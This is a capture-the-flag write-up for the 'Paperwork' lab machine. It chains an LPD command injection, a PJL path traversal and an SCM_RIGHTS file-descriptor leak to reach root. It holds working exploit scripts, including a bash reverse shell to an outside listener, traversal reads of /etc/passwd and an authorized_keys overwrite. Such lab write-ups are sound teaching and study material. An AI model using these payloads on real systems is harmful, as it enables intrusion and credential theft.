# Hack The Box — Paperwork (Season 11) — Full Writeup

- **Box:** Paperwork
- **OS:** Linux (Ubuntu 25.10)
- **Difficulty:** Easy
- **Domain:** `paperwork.htb`
- **Chain:** LPD command injection → PJL path traversal → `SCM_RIGHTS` fd leak → password reuse
- **Flags:** user `[REDACTED]`, root `[REDACTED]`

> Note: this machine was still **active** when I did it. Keep this writeup private until it retires — publishing solutions for active boxes goes against HTB's rules.

> IPs in this writeup change per instance. Mine were:
> - Target: `10.129.117.181` (earlier also `10.129.248.117` / `10.129.116.155`)
> - My VPN (`tun0`): `10.10.16.181`

---

## 0. Method I stuck to

The one rule I followed the whole way: **read the source, confirm from the box, then exploit.** Every service on this box exposes (or leaks) its own Python source, so at no point did I need to trust a guess or a public writeup's payload. Where I *did* guess (e.g. "9100 is PJL", "1337 is the root service"), I flagged it as a guess and then proved or disproved it against the actual target. That discipline caught two wrong assumptions before they cost me time (see §5.1 and §6.1).

---

## 1. Recon

### 1.1 Nmap

```bash
nmap -p- -sCV -T4 paperwork.htb
```

Result (trimmed):

```
22/tcp   open  ssh      OpenSSH 10.0p2 Ubuntu 5ubuntu5.4
80/tcp   open  http     nginx 1.28.0 (Ubuntu)
|_http-title: Intranet | Document Archiving Service
1515/tcp open  ifor-protocol?
|   Archive_Printer is ready and printing.
```

Three ports:

- **22** — SSH. Nothing to do here until I have a key/creds.
- **80** — nginx, redirects to the `paperwork.htb` vhost. A static "Document Archiving Service" intranet page.
- **1515** — nmap can't identify it (`ifor-protocol?` with a `?`). The banner `Archive_Printer is ready and printing.` is the tell: it's a **printer** service. nmap's guess of "ifor-protocol" is just from the port number and is wrong.

Add the host to `/etc/hosts`:

```bash
echo "10.129.117.181 paperwork.htb" | sudo tee -a /etc/hosts
```

**Environment gotcha (HTB VPN):** this box negotiates the large post-quantum `mlkem768x25519` SSH key exchange, whose oversized KEX packet can get black-holed by the VPN's default MTU. If SSH hangs later, set:

```bash
sudo ip link set dev tun0 mtu 1300
```

### 1.2 Getting the service source

The web app references an archive/spooler and links to a downloadable archive. Pulling it gave me a zip containing the source of the 1515 service:

```
paperwork-archive-v1.02.zip  ->  server.py
```

`server.py` is the source for the custom service on **port 1515**. Reading it is the whole point — that's where the first bug lives.

---

## 2. Understanding port 1515 (LPD)

### 2.1 What LPD / RFC 1179 is

**LPD (Line Printer Daemon)** is an old BSD network-printing protocol, normally on TCP **515** (this box put a custom one on **1515**). It's documented in **RFC 1179** (August 1990, "Informational" — written *after* the fact to describe what BSD already did, which is why implementations vary).

How it works on the wire, over one TCP connection:

1. **Command byte** — first byte tells the daemon the operation:
   - `\x01` print waiting jobs
   - `\x02` receive a job  ← the interesting one
   - `\x03` / `\x04` send queue state (short/long)
   - `\x05` remove jobs
   Immediately after that byte, on the same line, is the **queue name**, newline-terminated.
2. Inside "receive a job", a second-level sub-command byte:
   - `\x02` receive **control file**
   - `\x03` receive **data file**
   each followed by `<count> <name>` (bytes to expect, then a filename).
3. The **control file** carries metadata, one field per line, keyed by a leading capital letter: `H` host, `P` user, **`J` job name**, `C` class, etc.
4. The server ACKs each step with a single `\x00` byte (`OK`); non-zero = error.

The `J` (job name) field was designed in 1990 to be a harmless label shown next to your job in the queue. Nobody imagined a daemon would feed it to a shell.

### 2.2 The bug in server.py

```python
def handle_print_job(self, data):
    queue = data[1:].decode().strip()
    if queue not in VALID_QUEUE:      # VALID_QUEUE from env; real queue = archive_intake
        self.sock.send(b'\x01'); return
    self.sock.send(b'\x00')
    while True:
        chunk = self.sock.recv(1024)
        ...
        if subcommand == 2:  # control file
            ...
            job_name = "Unknown"
            for line in decoded_content.split('\n'):
                line = line.strip()
                if line.startswith('J'):
                    job_name = line[1:]
                    break
            subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

`job_name` comes straight from the attacker-controlled `J` line and is interpolated into a string executed with `shell=True` — i.e. handed to `/bin/sh -c`. Classic **command injection**. The server *thinks* it runs:

```
echo 'Archive: <job_name>' >> /tmp/archive.log
```

so I break out of the single-quoted string, run my command, and re-open a quote so the trailing `' >> ...` stays valid.

---

## 3. Foothold: LPD command injection → `lp` shell

### 3.1 Payload design

Injected `J` value:

```
x'; bash -c 'bash -i >& /dev/tcp/10.10.16.181/9001 0>&1'; echo '
```

which expands to:

```
echo 'Archive: x'; bash -c 'bash -i >& /dev/tcp/10.10.16.181/9001 0>&1'; echo '' >> /tmp/archive.log
```

The `bash -c '...'` wrapper is needed because `>&` and `/dev/tcp` are bash-isms — plain `/bin/sh` won't do that redirect.

### 3.2 Exploit script

```python
#!/usr/bin/env python3
import socket

TARGET = "10.129.116.155"   # box
LHOST  = "10.10.16.181"     # tun0
LPORT  = 9001
QUEUE  = "archive_intake"

payload = f"x'; bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'; echo '"
control = f"H{TARGET}\nJ{payload}\n"
header  = b"\x02" + f"{len(control)} cfA001exploit\n".encode()

s = socket.socket(); s.settimeout(10)
s.connect((TARGET, 1515))
s.send(b"\x02" + QUEUE.encode() + b"\n")   # select queue
s.send(header)                              # control-file header
s.recv(1)                                   # WAIT for the \x00 ack (critical)
s.send(control.encode())                    # deliver J line -> injection fires
try: s.recv(1)
except Exception: pass
s.close()
print("[+] sent")
```

**The one thing that trips people:** you must send the header, **wait for the `\x00` ack**, and *only then* send the control-file content. Send them together and the content gets swallowed into the header `recv()` and it hangs. The other failure mode is a wrong queue name (`archive_intake`).

### 3.3 Run it

```bash
# terminal 1
nc -lvnp 9001
# terminal 2
python3 exploit.py
```

Caught a shell as **lp**. Stabilise:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm
```

---

## 4. Post-foothold enumeration (as `lp`)

```bash
ss -tlnp
```

```
127.0.0.1:9100   LISTEN                # mystery service, localhost only
0.0.0.0:1515     users:python3 pid=992 # the LPD service I came in through (I own it -> I can see it)
127.0.0.1:1337   LISTEN                # another mystery service, localhost only
0.0.0.0:22 / 0.0.0.0:80 ...
```

```bash
ps aux   # (full version needed — first tries were truncated)
```

Relevant processes:

```
root       974  python3 /root/staging/CorpoSite/app.py
archivist  989  python3 ...                       # runs as archivist
lp         992  python3 /opt/LPDServer/server.py  # my entry service
root       ...  several root python procs
```

**Important reasoning note (what `ss`/`ps` do and don't prove):** the `9100` and `1337` socket lines had a *blank* process column because they're owned by other users and, as `lp`, the kernel won't show me process info for sockets I don't own. So `ss` gave me the ports but **not** the owning PIDs. `ps` lists processes but doesn't map them to ports. So "989/archivist owns 9100" was an **inference**, not a proven fact at this point — confirmed later only when writing to archivist's files through 9100 actually worked.

---

## 5. Privesc to `archivist`: PJL path traversal

### 5.1 Confirming 9100 is PJL (fingerprint by behaviour)

I assumed 9100 = PJL from the port convention (9100 is the universal raw-print / JetDirect port) and the printing theme — but assumption isn't proof, so I probed it:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL INFO ID\r\n\x1b%-12345X");print(s.recv(4096))'
# b'HP LASERJET 4ML\r\n'
```

Why this **proves** it's PJL:

- `\x1b%-12345X` is the PJL **UEL** (Universal Exit Language) sequence — a fixed HP-defined marker that means "a PJL command starts/ends here". Nothing but PJL recognises it.
- `@PJL INFO ID` means "printer, identify yourself."
- It replied with a **printer model string** — the exact protocol-correct response only a PJL speaker gives. A web server / SSH / random service would error, ignore, or banner differently.

So 9100 is a Python service **emulating** an HP LaserJet 4ML over PJL.

### 5.2 Why PJL matters — the FS commands

PJL isn't just for printing; it has filesystem commands for the printer's onboard storage (the `0:` volume):

- `FSUPLOAD` — read a file *off* the printer
- `FSDOWNLOAD` — write a file *onto* the printer
- `FSDIRLIST` — list a directory
- `FSMKDIR` — make a directory

On a real printer these are scoped to `0:/`. On this emulator, they weren't.

### 5.3 Confirming the traversal + enumerating

Directory list of the volume root:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL FSDIRLIST NAME=\"0:\\\" ENTRY=1 COUNT=20\r\n\x1b%-12345X");print(s.recv(8192).decode(errors="ignore"))'
```

```
. TYPE=DIR
.. TYPE=DIR
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119   # <- the emulator's own source
```

Read `/etc/passwd` via traversal:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL FSUPLOAD NAME=\"0:/../../../../../../etc/passwd\"\r\n\x1b%-12345X");print(s.recv(8192).decode(errors="ignore"))'
```

Traversal works. Key line:

```
archivist:x:1000:1000:archivist:/home/archivist:/bin/bash
```

So archivist's home is `/home/archivist` and their shell is `/bin/bash` (login will work).

### 5.4 Reading the emulator source (jetdirect.py)

`jetdirect.py` isn't on my filesystem as `lp` — it lives in the PJL service's working dir (the `0:/` volume, which maps to `/home/archivist/printer/`). Read it *through* FSUPLOAD:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL FSUPLOAD NAME=\"0:/jetdirect.py\"\r\n\x1b%-12345X");print(s.recv(16384).decode(errors="ignore"))'
```

The bug, confirmed in source:

```python
def _translate(self, path):
    clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
    return os.path.normpath(os.path.join(self._root, clean))
```

It strips `0:`, flips backslashes, strips leading slashes — but **never removes `../`**. `normpath(join(root, clean))` then happily resolves the `../` out of the root. A correct version would verify the resolved path still starts with `self._root`.

The source also answered three questions before I wrote anything:

1. **Does `FSDOWNLOAD` create parent dirs?** Yes — `os.makedirs(os.path.dirname(target), exist_ok=True)`. So no separate `FSMKDIR` for `.ssh` needed.
2. **Overwrite or append?** Overwrite — `open(target, "wb")`.
3. **Where is `0:/`?** Launched with a root-dir arg; log path hardcoded to `/home/archivist/printer/logs/commands.log`, so `0:/` = `/home/archivist/printer/`.

And crucially, the **argument order** the download handler expects:

```python
m = re.search(r'NAME\s*=\s*"([^"]+)"\s*SIZE\s*=\s*(\d+)', command, re.I)
```

→ `NAME="..." SIZE=...` in **that order** (NAME first). My first draft had SIZE first and would have failed the regex → `FILEERROR=1`. Reading the source caught it.

Also noted: every command line is logged to `commands.log` (`logging.info(f"Command: {line}")`) — irrelevant to the exploit but it becomes the trigger for the *root* stage (§6).

### 5.5 Writing my SSH key

Generate a keypair on my box:

```bash
ssh-keygen -t ed25519 -f archivist_key -N ""
cat archivist_key.pub
# ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO00iOeF3MQ1fnPDPVi9aYIlsSF5PklJBNNVdwR7ZJ03 haems@haems
```

**Two things I tried that failed first (documenting them):**

1. First `writekey.py` used bytes `%`-formatting: `b"...%-12345X...SIZE=%d..." % (...)`. The `%X` inside the UEL sequence made Python try to interpret it as a format spec → `TypeError: %X format: an integer is required, not bytes`. **Fix:** don't use `%`-formatting at all; build the bytes by concatenation.
2. The heredoc mangled the long `PUBKEY = b"..."` line (swallowed the start). **Fix:** write the pubkey to its own file and read it in, so the key never has to survive being embedded in a Python string inside a heredoc.

Working version:

```bash
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO00iOeF3MQ1fnPDPVi9aYIlsSF5PklJBNNVdwR7ZJ03 haems@haems' > /tmp/k.pub

cat > /tmp/writekey.py << 'EOF'
import socket
with open("/tmp/k.pub","rb") as f:
    PUBKEY = f.read()
    if not PUBKEY.endswith(b"\n"): PUBKEY += b"\n"
TARGET = b"0:/../../../../../../home/archivist/.ssh/authorized_keys"
cmd = b"\x1b%-12345X@PJL FSDOWNLOAD NAME=\"" + TARGET + b"\" SIZE=" + str(len(PUBKEY)).encode() + b"\r\n"
s = socket.socket(); s.connect(("127.0.0.1", 9100)); s.settimeout(5)
s.send(cmd + PUBKEY)
try: print(s.recv(4096).decode(errors="ignore"))
except Exception: pass
s.close()
print("[+] sent")
EOF
python3 /tmp/writekey.py     # -> OK
```

Note: `SIZE` must exactly equal the byte count (the script computes it with `len()`), and no trailing UEL after the key — the handler reads precisely `SIZE` bytes straight after the command line, so an extra UEL would corrupt the count.

Verify the write:

```bash
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL FSUPLOAD NAME=\"0:/../../../../../../home/archivist/.ssh/authorized_keys\"\r\n\x1b%-12345X");print(s.recv(4096).decode(errors="ignore"))'
# SIZE=93
# ssh-ed25519 AAAA...haems@haems
```

### 5.6 Log in as archivist

**Gotcha I hit:** I first ran `ssh` from *inside* the box (prompt was still `lp@paperwork`), where `archivist_key` doesn't exist. SSH runs from the **attacker** machine. From Kali:

```bash
cd ~/Desktop/htb/paperwork      # where archivist_key lives
ssh -i archivist_key archivist@paperwork.htb
```

```
archivist@paperwork:~$ cat user.txt
[REDACTED]
```

This also *retroactively proved* the 9100 service runs as archivist — only archivist could write archivist's `authorized_keys`.

---

## 6. Privesc to `root`: SCM_RIGHTS fd leak + password reuse

### 6.1 Finding the real service (another wrong assumption corrected)

As archivist, better recon:

```bash
ss -tlnp | grep 1337
ps aux | grep -iE '1337|python' | grep -v grep
```

```
127.0.0.1:1337 LISTEN                         # still blank owner (root)
root  974  python3 /root/staging/CorpoSite/app.py
root 1416  python3 /usr/bin/paperwork-daemon   # <- theme match, root
```

`/usr/bin/paperwork-daemon` is world-readable (started as `python3 /usr/bin/paperwork-daemon`, so it's a script):

```bash
cat /usr/bin/paperwork-daemon
```

**The assumption that was wrong:** I'd been treating the target as "TCP 1337." The source shows the daemon actually listens on a **Unix domain socket**, not TCP:

```python
socket_path = "/run/paperwork/mgmt.sock"
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.bind(socket_path)
os.chmod(socket_path, 0o660)
os.chown(socket_path, 0, 1000)   # owner root, GROUP gid 1000 = archivist
```

The `chown ... 1000` deliberately grants the **archivist group** access. (The TCP `1337` listener is a *different* root process — didn't need it.)

### 6.2 What the daemon does

```python
admin_fd = os.open("/etc/paperwork/admin_pins.conf", os.O_RDONLY)   # opened AS ROOT at startup
LOG_PATH = "/home/archivist/printer/logs/commands.log"

def scan_for_malice():
    with open(LOG_PATH) as f:
        content = f.read().upper()
        return any(t in content for t in ["FSQUERY", "FSUPLOAD", "FSDOWNLOAD"])

def trigger_lockdown(conn):
    log_fd = os.open(LOG_PATH, os.O_RDONLY)
    evidence_bundle = array.array("i", [log_fd, admin_fd])
    msg = b"ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED."
    conn.sendmsg([msg], [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)])
    ...

# on connect:
if scan_for_malice(): trigger_lockdown(conn)
else: <return a signed SYSTEM_CLEAN token = sha256("SYSTEM_CLEAN:" + secret)>
```

The vulnerability:

- `admin_fd` is an fd to a **root-only** file (`/etc/paperwork/admin_pins.conf`, holds `ADMIN_PASSWORD=...`), opened by the root process.
- `SCM_RIGHTS` is the Unix mechanism for **passing an open file descriptor across a socket**. The kernel does **not** re-check permissions on the receiving side — a passed fd carries the access the *sender* had.
- `trigger_lockdown` sends me that root-opened fd. So I inherit root's read on the admin file.
- The branch that leaks it fires when `scan_for_malice()` returns True — and that just checks **my own log** (`~/printer/logs/commands.log`) for PJL FS keywords, which I fully control.

### 6.3 Exploit

Confirm access to the socket:

```bash
ls -la /run/paperwork/mgmt.sock
# srw-rw---- 1 root archivist ... mgmt.sock
id
# uid=1000(archivist) gid=1000(archivist) groups=1000(archivist)   -> group match, I can connect
```

Guarantee the trigger fires, then receive the fds:

```bash
echo "FSUPLOAD trigger" >> /home/archivist/printer/logs/commands.log

cat > /tmp/getpin.py << 'EOF'
import socket, array, os
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")
fds = array.array("i")
msg, ancdata, flags, addr = sock.recvmsg(4096, socket.CMSG_LEN(2 * fds.itemsize))
print("msg:", msg)
for level, typ, data in ancdata:
    if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
        fds.frombytes(data[:len(data) - (len(data) % fds.itemsize)])
print("received fds:", list(fds))
for fd in fds:
    try:
        content = os.pread(fd, 4096, 0)
        print(f"--- fd {fd} ---")
        print(content.decode(errors="ignore"))
    except Exception as e:
        print(f"fd {fd} read error: {e}")
EOF
python3 /tmp/getpin.py
```

Output:

```
msg: b'ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.'
received fds: [4, 5]
--- fd 4 ---   (my command log — the "forensic evidence")
...
--- fd 5 ---
ADMIN_PASSWORD=[REDACTED]
```

fd 5 is the root-only `/etc/paperwork/admin_pins.conf`, leaked as an open descriptor.

### 6.4 Root via password reuse

The admin password turned out to be reused as root's own password:

```bash
su -
# Password: [REDACTED]
root@paperwork:~# cat root.txt
[REDACTED]
```

(If `su -` hadn't worked, the fallbacks were: the CorpoSite web app on 1337 as a root-run admin panel, or forging a `sha256("SYSTEM_CLEAN:" + secret)` token the daemon's clean-branch hinted at.)

---

## 7. Full chain summary

| Stage | As | Vuln | Primitive | Result |
|------|-----|------|-----------|--------|
| 1 | remote | LPD `J`-field command injection (`shell=True`) | reverse shell | `lp` |
| 2 | `lp` | PJL `_translate()` path traversal (no `../` filtering) | `FSDOWNLOAD` write of `authorized_keys` | `archivist` |
| 3 | `archivist` | `SCM_RIGHTS` fd leak from root daemon | receive root-opened fd, read admin pin | `root` (via password reuse) |

---

## 8. Lessons / takeaways

- **`shell=True` + string interpolation of any external input = command injection.** The LPD `J` field was "just a label" in 1990; the implementation made it shell input.
- **Path traversal is about the *resolved* path.** Stripping a volume prefix and flipping slashes isn't sanitisation; you must confirm the final normalised path stays inside the intended root.
- **`SCM_RIGHTS` bypasses permission checks on the receiver.** A privileged process passing an fd to a less-privileged one hands over its access to whatever that fd points at — the kernel does not re-validate. Never pass fds to root-only resources across a boundary you don't fully trust.
- **Credential reuse across a privilege boundary** turned an info-leak (an admin config value) into full root.
- **Fingerprint, don't assume.** Two of my working assumptions (9100 = PJL owned by archivist; 1337 = the root target) needed correcting against the box — one was confirmed by probe, one was flat wrong (Unix socket, not TCP). Reading each service's source before exploiting it caught a regex arg-order bug and a file-mode question before they wasted time.

---

## 9. Appendix — scripts

### exploit.py (LPD command injection → reverse shell)
```python
#!/usr/bin/env python3
import socket
TARGET, LHOST, LPORT, QUEUE = "10.129.116.155", "10.10.16.181", 9001, "archive_intake"
payload = f"x'; bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'; echo '"
control = f"H{TARGET}\nJ{payload}\n"
header  = b"\x02" + f"{len(control)} cfA001exploit\n".encode()
s = socket.socket(); s.settimeout(10); s.connect((TARGET, 1515))
s.send(b"\x02" + QUEUE.encode() + b"\n"); s.send(header); s.recv(1)
s.send(control.encode())
try: s.recv(1)
except Exception: pass
s.close(); print("[+] sent")
```

### writekey.py (PJL FSDOWNLOAD → authorized_keys)
```python
import socket
with open("/tmp/k.pub","rb") as f:
    PUBKEY = f.read()
    if not PUBKEY.endswith(b"\n"): PUBKEY += b"\n"
TARGET = b"0:/../../../../../../home/archivist/.ssh/authorized_keys"
cmd = b"\x1b%-12345X@PJL FSDOWNLOAD NAME=\"" + TARGET + b"\" SIZE=" + str(len(PUBKEY)).encode() + b"\r\n"
s = socket.socket(); s.connect(("127.0.0.1", 9100)); s.settimeout(5)
s.send(cmd + PUBKEY)
try: print(s.recv(4096).decode(errors="ignore"))
except Exception: pass
s.close(); print("[+] sent")
```

### getpin.py (SCM_RIGHTS fd leak → admin pin)
```python
import socket, array, os
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect("/run/paperwork/mgmt.sock")
fds = array.array("i")
msg, ancdata, flags, addr = sock.recvmsg(4096, socket.CMSG_LEN(2 * fds.itemsize))
print("msg:", msg)
for level, typ, data in ancdata:
    if level == socket.SOL_SOCKET and typ == socket.SCM_RIGHTS:
        fds.frombytes(data[:len(data) - (len(data) % fds.itemsize)])
print("received fds:", list(fds))
for fd in fds:
    try:
        print(f"--- fd {fd} ---"); print(os.pread(fd, 4096, 0).decode(errors="ignore"))
    except Exception as e:
        print(f"fd {fd} read error: {e}")
```

### Useful one-liners
```bash
# PJL fingerprint
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL INFO ID\r\n\x1b%-12345X");print(s.recv(4096))'
# PJL read a file (traversal)
python3 -c 'import socket;s=socket.socket();s.connect(("127.0.0.1",9100));s.settimeout(5);s.send(b"\x1b%-12345X@PJL FSUPLOAD NAME=\"0:/../../../../../../etc/passwd\"\r\n\x1b%-12345X");print(s.recv(8192).decode(errors="ignore"))'
```
